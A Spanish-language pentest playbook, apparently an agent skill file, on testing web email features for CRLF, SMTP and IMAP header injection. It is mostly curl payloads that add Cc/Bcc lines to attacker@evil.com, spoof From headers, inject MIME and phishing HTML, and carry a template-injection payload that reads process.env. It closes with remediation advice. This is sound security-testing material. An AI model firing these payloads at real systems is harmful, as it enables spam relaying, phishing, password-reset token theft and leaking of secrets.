---
name: pruebas-de-inyeccion-de-encabezados-de-correo
description: Prueba la funcionalidad de correo electrónico en aplicaciones web (formularios
  de contacto, restablecimiento de contraseña, suscripciones a boletines) en busca de
  inyección de encabezados CRLF/SMTP usando Burp Suite y OWASP ZAP, verificando si
  los atacantes pueden inyectar encabezados, modificar destinatarios o abusar de los
  formularios como retransmisor de spam. Úselo al probar cualquier función de envío de
  correo impulsada por entradas del usuario durante una prueba de penetración.
domain: cybersecurity
subdomain: web-application-security
tags:
- inyeccion-de-correo
- inyeccion-smtp
- inyeccion-crlf
- inyeccion-de-encabezados
- retransmisor-de-spam
- formulario-de-contacto
- seguridad-de-correo
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1055
---

# Pruebas de inyección de encabezados de correo

## Cuándo utilizar
- Al probar formularios de contacto, formularios de comentarios o funciones de "enviar por correo a un amigo"
- Durante evaluaciones de la funcionalidad de correos de restablecimiento de contraseña
- Al probar sistemas de suscripción a boletines o notificaciones por correo
- Durante pruebas de penetración de aplicaciones que envían correos basados en entrada del usuario
- Al auditar endpoints de API relacionados con correo electrónico en busca de inyección de encabezados

## Requisitos previos
- Burp Suite para interceptar y modificar solicitudes HTTP
- Comprensión del protocolo SMTP y la estructura de encabezados de correo electrónico
- Conocimiento de técnicas de inyección CRLF (secuencias `\r\n`)
- Cuentas de correo de prueba para recibir los correos inyectados
- Acceso a las funciones de la aplicación que desencadenan el envío de correos
- Acceso a los registros del servidor SMTP para monitorear intentos de inyección

## Flujo de trabajo

### Paso 1 — Identificar puntos de inyección de correo
```bash
# Identify form fields that end up in email headers:
# - "From" name or email address fields
# - "To" or "CC" fields in sharing features
# - Subject line inputs
# - Reply-To fields

# Common endpoints:
# POST /contact - Contact forms
# POST /share - Share via email features
# POST /invite - Invitation systems
# POST /api/send-email - Email API endpoints
# POST /forgot-password - Password reset forms

# Test basic functionality first
curl -X POST http://target.com/contact \
  -d "name=Test&email=test@test.com&subject=Hello&message=Test message"
```

### Paso 2 — Probar inyección de encabezados CRLF
```bash
# Inject additional email headers via CRLF in the email field
curl -X POST http://target.com/contact \
  -d "name=Test&email=test@test.com%0ACc:attacker@evil.com&message=Test"

# Inject BCC header
curl -X POST http://target.com/contact \
  -d "name=Test&email=test@test.com%0ABcc:attacker@evil.com&message=Test"

# Inject via the name field
curl -X POST http://target.com/contact \
  -d "name=Test%0ACc:attacker@evil.com&email=test@test.com&message=Test"

# Inject via subject field
curl -X POST http://target.com/contact \
  -d "name=Test&email=test@test.com&subject=Hello%0ABcc:attacker@evil.com&message=Test"

# Try different CRLF encoding variants
# %0D%0A (CRLF)
curl -X POST http://target.com/contact \
  -d "email=test@test.com%0D%0ACc:attacker@evil.com"

# %0A (LF only)
curl -X POST http://target.com/contact \
  -d "email=test@test.com%0ACc:attacker@evil.com"

# %0D (CR only)
curl -X POST http://target.com/contact \
  -d "email=test@test.com%0DCc:attacker@evil.com"

# Double encoding
curl -X POST http://target.com/contact \
  -d "email=test@test.com%250ACc:attacker@evil.com"
```

### Paso 3 — Inyectar contenido de correo personalizado
```bash
# Override email body by injecting Content-Type and body
curl -X POST http://target.com/contact \
  -d "email=test@test.com%0AContent-Type:text/html%0A%0A<h1>Phishing</h1>"

# Inject additional MIME parts
curl -X POST http://target.com/contact \
  -d "email=test@test.com%0AContent-Type:multipart/mixed;boundary=boundary123%0A--boundary123%0AContent-Type:text/html%0A%0A<script>alert(1)</script>"

# Override From header for email spoofing
curl -X POST http://target.com/contact \
  -d "email=test@test.com%0AFrom:ceo@target.com"

# Inject Reply-To for phishing
curl -X POST http://target.com/contact \
  -d "email=test@test.com%0AReply-To:attacker@evil.com"
```

### Paso 4 — Probar inyección IMAP/SMTP
```bash
# IMAP command injection via email field
curl -X POST http://target.com/webmail/search \
  -d "query=test%0AEXAMINE INBOX"

# SMTP command injection
curl -X POST http://target.com/api/send \
  -d "to=test@test.com%0ARCPT TO:attacker@evil.com"

# SMTP VRFY command injection
curl -X POST http://target.com/api/verify \
  -d "email=test@test.com%0AVRFY admin"

# Test SMTP relay abuse
curl -X POST http://target.com/contact \
  -d "email=test@test.com%0ATo:victim1@target.com%0ATo:victim2@target.com%0ATo:victim3@target.com"
```

### Paso 5 — Probar APIs de correo basadas en JSON
```bash
# JSON API header injection
curl -X POST http://target.com/api/send-email \
  -H "Content-Type: application/json" \
  -d '{"to":"test@test.com\nCc:attacker@evil.com","subject":"Test","body":"Test"}'

# Array injection for multiple recipients
curl -X POST http://target.com/api/send-email \
  -H "Content-Type: application/json" \
  -d '{"to":["test@test.com","attacker@evil.com"],"subject":"Test","body":"Test"}'

# Template injection in email body
curl -X POST http://target.com/api/send-email \
  -H "Content-Type: application/json" \
  -d '{"to":"test@test.com","subject":"Test","body":"{{constructor.constructor(\"return process.env\")()}}"}'
```

### Paso 6 — Validar hallazgos
```bash
# Check if injected CC/BCC emails were received
# Monitor attacker@evil.com inbox for received copies

# Verify header injection via email raw source
# In received email, check "View Original" or "Show Headers"
# Look for injected Cc:, Bcc:, From:, or Reply-To: headers

# Test if the application is usable as a spam relay
# by injecting multiple recipients in BCC

# Document the full injection chain
# 1. Injection point (which field)
# 2. Encoding required (CRLF, URL encoding)
# 3. Impact (spam relay, phishing, data theft)
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| Inyección CRLF | Inyección de caracteres de retorno de carro y salto de línea para crear nuevos encabezados de correo |
| Inyección de encabezados | Adición de encabezados no autorizados (Cc, Bcc, From) a correos salientes |
| Retransmisor de spam | Abuso de la funcionalidad de correo para enviar spam a destinatarios arbitrarios |
| Suplantación de correo | Modificación de encabezados From o Reply-To para suplantar a remitentes confiables |
| Manipulación MIME | Inyección de límites MIME para sobrescribir el contenido del cuerpo del correo |
| Inyección de comandos SMTP | Inyección de comandos SMTP sin procesar mediante parámetros de correo sin sanitizar |
| Caracteres de nueva línea | `\r\n` (CRLF), `\n` (LF), `\r` (CR) utilizados para separar encabezados de correo |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| Burp Suite | Proxy HTTP para modificar envíos de formularios relacionados con correo |
| swaks | Navaja suiza para pruebas SMTP y validación de inyección de encabezados |
| OWASP ZAP | Escáner automatizado con detección de inyección de correo |
| mailhog | Servidor SMTP local de pruebas para capturar correos inyectados |
| smtp4dev | Servidor SMTP de desarrollo para monitorear resultados de inyección de correo |
| Nuclei | Escáner de plantillas con detección de inyección de encabezados de correo |

## Escenarios comunes

1. **Retransmisor de spam** — Inyectar encabezados BCC para retransmitir correos masivos a través del servidor SMTP objetivo, omitiendo filtros de spam que confían en el dominio remitente
2. **Phishing mediante formulario de contacto** — Modificar encabezados From y Reply-To para enviar correos de phishing que parezcan provenir de la organización objetivo
3. **Secuestro de restablecimiento de contraseña** — Inyectar encabezado CC en el flujo de restablecimiento de contraseña para recibir una copia de los tokens enviados a la víctima
4. **Sobrescritura de contenido de correo** — Inyectar encabezados MIME Content-Type para reemplazar el cuerpo legítimo del correo por contenido malicioso de phishing
5. **Abuso de correo interno** — Usar inyección de encabezados para enviar correos a direcciones internas normalmente inaccesibles desde la aplicación

## Formato de salida

```
## Email Header Injection Report
- **Target**: http://target.com/contact
- **Injection Point**: email field in contact form
- **Encoding Required**: URL-encoded LF (%0A)

### Findings
| # | Field | Payload | Result | Severity |
|---|-------|---------|--------|----------|
| 1 | email | test@test.com%0ACc:evil@evil.com | CC header injected | High |
| 2 | email | test@test.com%0ABcc:evil@evil.com | BCC header injected | High |
| 3 | name | Test%0AFrom:ceo@target.com | From spoofing | Medium |

### Remediation
- Validate email addresses with strict regex rejecting newline characters
- Strip \r, \n, and encoded variants from all email-related input
- Use parameterized email APIs that separate headers from data
- Implement rate limiting on email-sending functionality
```
